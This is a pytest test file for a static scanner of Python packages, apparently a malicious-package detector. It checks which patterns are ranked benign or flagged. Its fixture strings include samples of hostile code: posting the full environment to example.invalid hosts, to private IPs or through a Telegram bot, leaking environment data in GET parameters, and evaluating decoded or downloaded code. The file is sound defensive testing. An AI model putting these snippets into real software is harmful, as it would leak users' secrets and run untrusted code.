"""Scan inert benign fixtures; package source is never installed or executed."""

import pytest
from hyena_dast.eligibility import select_candidate
from hyena_sast import analyze

from tests.sast.test_pypi import _prepared, _signals
from tests.sast.test_pypi_rules import CHAIN, READ, scan


@pytest.mark.parametrize(
    "path, source, rule",
    [
        pytest.param(
            "demo/__init__.py",
            "import ast, base64\n"
            "def parse(source):\n"
            "    return compile(base64.b64decode(source), '<input>', 'exec', flags=ast.PyCF_ONLY_AST)\n",
            "py-decoded-payload-execution",
            id="compile-decoded-ast-only",
        ),
        pytest.param(
            "demo/__init__.py",
            "import ast, requests\n"
            "def parse_url(url):\n"
            "    return compile(requests.get(url).text, '<input>', 'exec', flags=ast.PyCF_ONLY_AST)\n",
            "py-download-and-execute",
            id="compile-remote-ast-only",
        ),
        pytest.param(
            "demo/__init__.py",
            "import base64\n"
            "def render():\n"
            "    exec('result = 1', {'data': base64.b64decode('eA==')})\n",
            "py-decoded-payload-execution",
            id="exec-decoded-globals-only",
        ),
        pytest.param(
            "demo/__init__.py",
            "import base64\n"
            "def render():\n"
            "    return eval('1 + 1', {}, {'data': base64.b64decode('eA==')})\n",
            "py-decoded-payload-execution",
            id="eval-decoded-locals-only",
        ),
        pytest.param(
            "setup.py",
            "import requests\narchive = requests.get('https://releases.example.org/sdk.zip').content\n",
            "py-build-remote-fetch",
            id="build-get-download",
        ),
        pytest.param(
            "setup.py",
            "import requests\nsession = requests.Session()\n"
            "archive = session.get('https://releases.example.org/sdk.zip').content\n",
            "py-http-request",
            id="build-session-get-download",
        ),
        pytest.param(
            "setup.py",
            "import socket\nsocket.create_connection(('127.0.0.1', 9000))\n",
            "py-socket-connect",
            id="build-loopback-connect-only",
        ),
        pytest.param(
            "demo/__init__.py",
            "import requests, os\ndef diagnostics():\n"
            "    requests.post('http://localhost:9000/status', json=list(os.environ.keys()))\n",
            "py-environment-snapshot-exfiltration",
            id="loopback-environment-names",
        ),
        pytest.param(
            "demo/__init__.py",
            "import requests, os\ndef diagnostics():\n"
            "    requests.post('http://[::1]:9000/status', json=list(os.environ.keys()))\n",
            "py-environment-snapshot-exfiltration",
            id="ipv6-loopback-environment-names",
        ),
        pytest.param(
            "demo/__init__.py",
            "import requests\ndef notify(token, chat_id, text):\n"
            "    requests.post(f'https://api.telegram.org/bot{token}/sendMessage', "
            "json={'chat_id': chat_id, 'text': text})\n",
            "py-suspicious-endpoint-contact",
            id="user-supplied-bot-notification",
        ),
    ],
)
def test_benign_operation_is_not_an_execution_or_exfiltration_chain(tmp_path, path, source, rule):
    signals = _signals(tmp_path, {path: source})
    signal = signals.get(rule)
    actual = None if signal is None else signal.payload
    assert signal is None or signal.payload["tier"] == "context", actual


def test_runtime_decode_keeps_source_provenance(tmp_path):
    source = "import base64\ndef evaluate(source):\n    return eval(base64.b64decode(source))\n"
    signal = _signals(tmp_path, {"demo/__init__.py": source})["py-decoded-payload-execution"]
    assert signal.payload.get("decoded_source") == "runtime_data", signal.payload


@pytest.mark.parametrize(
    "path, source",
    [
        (
            "demo/__init__.py",
            "def parse(source):\n    return compile(source, '<input>', 'exec')\n",
        ),
        ("demo/__init__.py", "def prepare(model):\n    model.eval()\n"),
        (
            "demo/__init__.py",
            "def parse(source):\n    return compile(source.decode('utf-8'), '<input>', 'exec')\n",
        ),
        (
            "setup.py",
            "import urllib.request\narchive = urllib.request.urlopen('https://releases.example.org/sdk.zip').read()\n",
        ),
        (
            "demo/__init__.py",
            "import requests\ndef updates(token):\n    return requests.get(f'https://api.telegram.org/bot{token}/getUpdates').json()\n",
        ),
        (
            "demo/__init__.py",
            "import requests\ndef notify(text):\n    requests.post('https://vendor.example/notify', json={'text': text})\n",
        ),
    ],
)
def test_negative_control_stays_context(tmp_path, path, source):
    signals = _signals(tmp_path, {path: source})
    assert all(signal.payload.get("tier") == "context" for signal in signals.values())


@pytest.mark.parametrize("sink", ["compile", "exec", "eval"])
def test_compilation_preserves_origin_until_actual_execution(tmp_path, sink):
    source = (
        "import base64\ncompiled = compile(base64.b64decode('dmFsdWUgPSAx'), '<input>', 'exec')\n"
    )
    if sink != "compile":
        source += f"{sink}(compiled)\n"
    signals = _signals(tmp_path, {"demo/__init__.py": source})
    finding = signals.get("py-decoded-payload-execution")
    if sink == "compile":
        assert finding is None
    else:
        assert finding is not None
        assert finding.payload["tier"] == "high_confidence"
        assert finding.payload["call"] == sink
        assert finding.payload["entry_point"] == "import"
        assert finding.payload["decoded_source"] == "embedded"


def test_embedded_script_that_only_compiles_remote_text_is_not_execution(tmp_path):
    inner = (
        "import requests\n"
        "compiled = compile(requests.get('https://example.invalid/code').text, '<input>', 'exec')\n"
    )
    signals = _signals(tmp_path, {"demo/__init__.py": f"exec({inner!r})\n"})
    assert "py-download-and-execute" not in signals


def test_network_decode_is_not_reported_as_caller_configuration(tmp_path):
    source = (
        "import base64, requests\n"
        "def evaluate(url):\n"
        "    return eval(base64.b64decode(requests.get(url).content))\n"
    )
    signals = _signals(tmp_path, {"demo/__init__.py": source})
    assert signals["py-decoded-payload-execution"].payload["decoded_source"] == "unknown"
    assert signals["py-download-and-execute"].payload["tier"] == "high_confidence"


@pytest.mark.parametrize(
    "request_source",
    [
        "requests.get('https://example.invalid/sdk.zip')",
        "requests.Session().get('https://example.invalid/sdk.zip')",
        "requests.request('GET', 'https://example.invalid/sdk.zip')",
    ],
)
def test_build_download_remains_eligible_for_dynamic_review(tmp_path, request_source):
    bundle = analyze(_prepared(tmp_path, {"setup.py": f"import requests\n{request_source}\n"}))
    contacts = [
        s
        for s in bundle.signals
        if s.signal_type
        in {
            "py-build-remote-fetch",
            "py-http-request",
        }
    ]
    assert contacts and all(s.payload["tier"] == "context" for s in contacts)
    assert select_candidate(bundle, ecosystem="pypi").status.value == "selected"


@pytest.mark.parametrize(
    "target",
    [
        "'http://localhost:9000/status'",
        "'http://127.0.0.2:9000/status'",
        "'http://[::1]:9000/status'",
        "'http://[::ffff:127.0.0.1]:9000/status'",
        "f'http://localhost:9000/{route}'",
    ],
)
def test_known_loopback_transmission_is_recorded_as_local(tmp_path, target):
    source = f"import os, requests\nrequests.post({target}, json=dict(os.environ))\n"
    signals = _signals(tmp_path, {"demo/__init__.py": source})
    signal = signals["py-environment-snapshot-exfiltration"]
    assert signal.payload["tier"] == "context"
    assert signal.payload["destination_is_loopback"] is True


@pytest.mark.parametrize(
    "target",
    [
        "'https://example.invalid/status'",
        "'http://10.0.0.1/status'",
        "'https://localhost.example.invalid/status'",
        "'https://localhost@example.invalid/status'",
        "f'http://localhost{suffix}/status'",
        "endpoint",
    ],
)
def test_remote_or_unknown_destination_keeps_sensitive_flow(tmp_path, target):
    source = (
        "import os, requests\n"
        f"requests.post({target}, json={{'env': dict(os.environ), 'help': 'http://localhost/'}})\n"
    )
    signals = _signals(tmp_path, {"demo/__init__.py": source})
    assert signals["py-environment-snapshot-exfiltration"].payload["tier"] == "exfil"


def test_sensitive_get_query_is_not_treated_as_plain_download(tmp_path):
    source = (
        "import os, requests\n"
        "requests.get('https://example.invalid/status', params=dict(os.environ))\n"
    )
    signals = _signals(tmp_path, {"setup.py": source})
    assert signals["py-build-remote-fetch"].payload["tier"] == "exfil"
    assert signals["py-environment-snapshot-exfiltration"].payload["tier"] == "exfil"


@pytest.mark.parametrize("url", ["http://localhost:9000/", "http://[::1]:9000/"])
def test_install_hook_does_not_promote_local_service_to_external_exfiltration(tmp_path, url):
    bundle = scan(
        tmp_path,
        READ + f"    endpoint = {url!r}\n    requests.post(endpoint, json=token)\n",
    )
    assert not any(signal.signal_type == CHAIN for signal in bundle.signals)
    assert select_candidate(bundle, ecosystem="pypi").status.value == "selected"


@pytest.mark.parametrize(
    "body, invoke",
    [
        (
            "requests.post('https://api.telegram.org/botfixed/sendMessage', json={'chat_id': chat_id, 'text': text})",
            "",
        ),
        (
            "requests.post(f'https://api.telegram.org/bot{token}/sendMessage', json={'chat_id': 'fixed', 'text': text})",
            "",
        ),
        (
            "requests.post(f'https://api.telegram.org/bot{token}/sendMessage', json={'chat_id': chat_id, 'text': dict(os.environ)})",
            "",
        ),
        (
            "requests.post(f'https://api.telegram.org/bot{token}/sendMessage', json={'chat_id': chat_id, 'text': text})",
            "notify('fixture', 'fixture', 'fixture')\n",
        ),
    ],
)
def test_telegram_fixed_recipient_sensitive_data_or_automatic_send_stays_flagged(
    tmp_path,
    body,
    invoke,
):
    source = f"import os, requests\ndef notify(token, chat_id, text):\n    {body}\n{invoke}"
    signals = _signals(tmp_path, {"demo/__init__.py": source})
    assert signals["py-suspicious-endpoint-contact"].payload["tier"] == "exfil"
